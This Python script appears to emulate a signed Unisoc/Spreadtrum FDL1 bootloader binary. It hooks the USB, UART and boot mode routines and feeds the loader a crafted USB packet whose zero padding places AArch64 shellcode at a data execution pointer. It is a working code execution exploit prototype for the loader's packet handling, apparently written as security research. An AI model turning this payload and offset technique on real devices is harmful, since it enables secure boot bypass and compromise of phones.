import os
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from emu_rpc import TraceOptions, memrange
from emulator import IdaEmu

path = ""
filename = os.path.join(path, "fdl1-sign.bin")
fsize = os.stat(filename).st_size

usb_out_endpoint_buf = 0x14BC0
stack = 0x4000000

a = IdaEmu(arch="aarch64", stack=stack, options={"vfp": False})
a.map_region(stack, 0x1000, name="stack_guard")
a.map_region(0x32000000, 0x1000000, name="mmio")
uart_reg = 0x70100000
usb_reg = 0x20200000
usb_reg2 = 0x5FFF0000
a.map_region(usb_reg, 0x1000, name="usb_reg")
a.map_region(usb_reg2, 0x1000, name="usb_reg2")
a.map_region(uart_reg, 0x1000, name="uart_reg")

a.set_mem_hook(memrange(start=0x327D0134, access="R", value=0x40))
a.set_mem_hook(memrange(start=0x32050058, access="R", value=0x0))
a.set_mem_hook(memrange(start=0x32100030, access="R", value=0x800))
a.set_mem_hook(memrange(start=0x3210002C, access="R", value=0x0))  # PC D994
a.set_mem_hook(memrange(start=uart_reg + 0xC, access="R", value=0x0))  # Uart RDY
a.set_mem_hook(memrange(start=0x31000104, access="R", value=0x8))  # PC 73F0

a.setMemoryFileData(filename=filename, base=0x5700, offset=0x200)
a.skip(address=0x604C)
a.skip(address=0x6054)


def dmc_print_str(uc, out, args):
    val = a.read_cstring(args[0])
    print(f"dmc_print_str {a.PC():#x}: {val}")


a.hook(0x63C8, dmc_print_str, 1, False, name="dmc_print_str")

pos = 0


def FDL_UsbGetChar(uc, out, args):
    global pos
    resp = 0x7E if pos == 0 else 0
    print(f"FDL_UsbGetChar {a.PC():#x}: {resp:#x}")
    pos += 1
    return resp


a.hook(0xFD90, FDL_UsbGetChar, 2, False, name="FDL_UsbGetChar")


def FDL_UsbWrite(uc, out, args):
    buf = a.mem_read(args[1], args[2])
    print(f"FDL_UsbWrite {a.PC():#x}: {buf.hex()}")
    return 0


a.hook(0xFD70, FDL_UsbWrite, 3, False, name="FDL_UsbWrite")


def FDL_GetBootMode(uc, out, args):
    print(f"FDL_GetBootMode {a.PC():#x}: 0x5A")
    return 0x5A


a.hook(0x5820, FDL_GetBootMode, 1, False, name="FDL_GetBootMode")

idx = 0
data_exec_ptr = 0xFF54
PKT_OFFSET = 0x9640 + 0x14
START_OF_SHELLCODE = data_exec_ptr - PKT_OFFSET
shellcode = b"\xaa\x7b\xbd\xa9\xfd\x03\x00\x91\x01\x10\x40\xb9\x21\x00\x80\x52\x01\x10\x00\xb9\x00\x10\x80\x52\x71\xfb\xff\x97\x20\x00\x80\x52\xfd\x7b\xc3\xa8\xc0\x03\x5f\xd6\x7e"
pkt = b"\x00" * START_OF_SHELLCODE + shellcode
data = [pkt]


def usb_handler(uc, out, args):
    global idx
    buf, length_ptr = args[0], args[1]
    print("usb_handler:" + bytes(a.mem_read(usb_out_endpoint_buf, 8)).hex())
    if idx >= len(data):
        a.write_u32(length_ptr, 0)
        return 0
    a.mem_write(buf, data[idx])
    a.mem_write(usb_out_endpoint_buf, data[idx])
    a.write_u32(length_ptr, len(data[idx]))
    idx += 1
    return 0


a.hook(0xF460, usb_handler, 2, False, name="usb_handler")

a.skip_funcs(
    {
        0xDEEC: 0,  # regulator_set_voltage
        0xC448: 0,  # dram_type_pinmux_auto_detect
    }
)
a.break_n_jump(from_address=0x6184, to_address=0x61A0)  # Skip wait loop
a.break_n_jump(from_address=0x8818, to_address=0x88A4)  # Skip dram init
a.break_n_jump(from_address=0x88CC, to_address=0x88F8)
a.break_n_read(address=0xFC74, register="W2", name="FC74")
a.break_n_read(address=0xFC20, register="X1", name="usb_out_endpoint_buf")

print("-------")
a.setTrace(
    TraceOptions.TRACE_CODE
    | TraceOptions.TRACE_DATA_READ
    | TraceOptions.TRACE_DATA_WRITE
)
a.eFunc(0x5700, 0xF968, [])
print(f"PC:  {a.getReg('PC'):#x}")
print(f"X0:  {a.getReg('X0'):#x}")
print(f"X1:  {a.getReg('X1'):#x}")
print(f"X20: {a.getReg('X20'):#x}")
print("Packet buffer inited as:")
a.showData(fmt="<I", addr=0x14B80, count=0x6)
print("Packet buffer contains:")
a.showData(fmt="B", addr=0x9640, count=0x1000)
a.showData(fmt="B", addr=data_exec_ptr - 0x20, count=0x100)
a.showData(fmt="B", addr=data_exec_ptr, count=0x100)
